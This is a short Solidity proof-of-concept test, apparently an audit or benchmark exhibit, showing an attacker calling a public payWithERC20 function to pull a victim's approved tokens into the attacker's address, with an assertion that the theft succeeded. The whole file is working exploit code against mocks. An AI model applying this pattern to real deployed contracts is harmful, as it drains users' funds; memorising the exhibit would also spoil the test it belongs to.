// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_406_L11_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 100e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        uint256 before = mockToken.balanceOf(ATTACKER);

        // Attacker directly calls public payWithERC20 to drain victim's approval
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        uint256 gained = mockToken.balanceOf(ATTACKER) - before;
        assertEq(gained, 100e18, "attacker did not steal victim tokens");
    }
}
